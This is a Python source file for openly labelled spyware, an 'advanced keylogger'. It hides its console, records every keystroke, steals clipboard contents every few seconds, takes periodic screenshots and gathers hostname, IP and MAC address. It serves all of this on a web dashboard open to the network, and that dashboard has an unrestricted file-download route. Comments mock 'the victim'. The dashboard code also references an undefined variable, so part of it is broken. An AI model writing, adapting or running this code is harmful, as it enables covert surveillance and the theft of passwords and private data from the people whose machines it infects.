import os
import sys
import platform
import threading
import time
import pyperclip
from flask import Flask, render_template_string, send_file
import pynput.keyboard
from pynput.keyboard import Key, Listener
import pyautogui
from PIL import ImageGrab
import socket
import uuid
import psutil

# ===== [OS DETECTION] =====
OS = platform.system().lower()
LOG_FILE = {
    "windows": os.path.join(os.getenv('APPDATA'), 'Microsoft', 'Windows', 'logs.txt'),
    "linux": '/var/log/system.logs',
    "darwin": os.path.expanduser('~/Library/Logs/keylogger.log')
}[OS]

# ===== [STEALTH MODE] =====
def hide_console():
    if OS == "windows":
        import ctypes
        ctypes.windll.kernel32.FreeConsole()
    elif OS == "linux":
        os.system("nohup " + sys.argv[0] + " > /dev/null 2>&1 &")
        sys.exit()

# ===== [KEYLOGGER CORE] =====
def on_press(key):
    try:
        with open(LOG_FILE, 'a') as f:
            if key == Key.space:
                f.write(' [SPACE] ')
            elif key == Key.enter:
                f.write(' [ENTER]\n')
            elif key == Key.backspace:
                f.write(' [BACKSPACE] ')
            elif key == Key.tab:
                f.write(' [TAB] ')
            elif key == Key.shift or key == Key.shift_r:
                f.write(' [SHIFT] ')
            elif key == Key.ctrl or key == Key.ctrl_r:
                f.write(' [CTRL] ')
            elif key == Key.esc:
                f.write(' [ESC] ')
            elif key == Key.delete:
                f.write(' [DEL] ')
            else:
                f.write(f'{key.char}')
    except Exception as e:
        pass  # Silent fail (no errors)

# ===== [CLIPBOARD STEALER] =====
def steal_clipboard():
    while True:
        try:
            clipboard_data = pyperclip.paste()
            with open(LOG_FILE, 'a') as f:
                f.write(f"\n[CLIPBOARD]: {clipboard_data}\n")
        except:
            pass
        time.sleep(5)

# ===== [SCREENSHOT CAPTURE] =====
def capture_screenshot():
    while True:
        try:
            screenshot = ImageGrab.grab()
            screenshot.save(f"screenshot_{int(time.time())}.png")
        except:
            pass
        time.sleep(30)

# ===== [SYSTEM INFO STEALER] =====
def steal_system_info():
    hostname = socket.gethostname()
    ip = socket.gethostbyname(hostname)
    mac = ':'.join(['{:02x}'.format((uuid.getnode() >> elements) & 0xff) for elements in range(0,2*6,2)][::-1])
    cpu = psutil.cpu_percent()
    ram = psutil.virtual_memory().percent
    with open(LOG_FILE, 'a') as f:
        f.write(f"\n[SYSTEM INFO]: Hostname: {hostname}, IP: {ip}, MAC: {mac}, CPU: {cpu}%, RAM: {ram}%\n")

# ===== [WEB DASHBOARD] =====
app = Flask(__name__)

HTML_TEMPLATE = """
<!DOCTYPE html>
<html>
<head>
    <title>🔥 Advanced Keylogger Dashboard 🔥</title>
    <style>
        body { background: #121212; color: #00ff00; font-family: monospace; }
        .logs { white-space: pre; border: 1px solid #00ff00; padding: 10px; }
        .screenshot { margin: 10px; border: 1px solid #00ff00; }
    </style>
</head>
<body>
    <h1>👹 ADVANCED KEYLOGGER DASHBOARD 👹</h1>
    <h2>OS: {{ os }} | IP: {{ ip }} | MAC: {{ mac }}</h2>
    <h3>Keystrokes:</h3>
    <div class="logs">{{ logs }}</div>
    <h3>Screenshots:</h3>
    {% for screenshot in screenshots %}
        <img src="{{ screenshot }}" class="screenshot" width="300">
    {% endfor %}
    <script>setInterval(() => location.reload(), 2000);</script>
</body>
</html>
"""

@app.route('/')
def show_logs():
    try:
        with open(LOG_FILE, 'r') as f:
            logs = f.read()
    except:
        logs = "No logs yet... or the victim ain't typing shit 😈"

    screenshots = [f for f in os.listdir() if f.startswith('screenshot_')]
    return render_template_string(HTML_TEMPLATE, logs=logs, os=OS.upper(), ip=socket.gethostbyname(socket.gethostname()), mac=mac, screenshots=screenshots)

@app.route('/download/<filename>')
def download_file(filename):
    return send_file(filename, as_attachment=True)

# ===== [MAIN EXECUTION] =====
if __name__ == '__main__':
    # Hide console (stealth mode)
    hide_console()

    # Steal system info
    steal_system_info()

    # Start keylogger in background thread
    threading.Thread(target=lambda: Listener(on_press=on_press).start(), daemon=True).start()

    # Start clipboard stealer
    threading.Thread(target=steal_clipboard, daemon=True).start()

    # Start screenshot capture
    threading.Thread(target=capture_screenshot, daemon=True).start()

    # Start web server
    app.run(host='0.0.0.0', port=8080, debug=False)
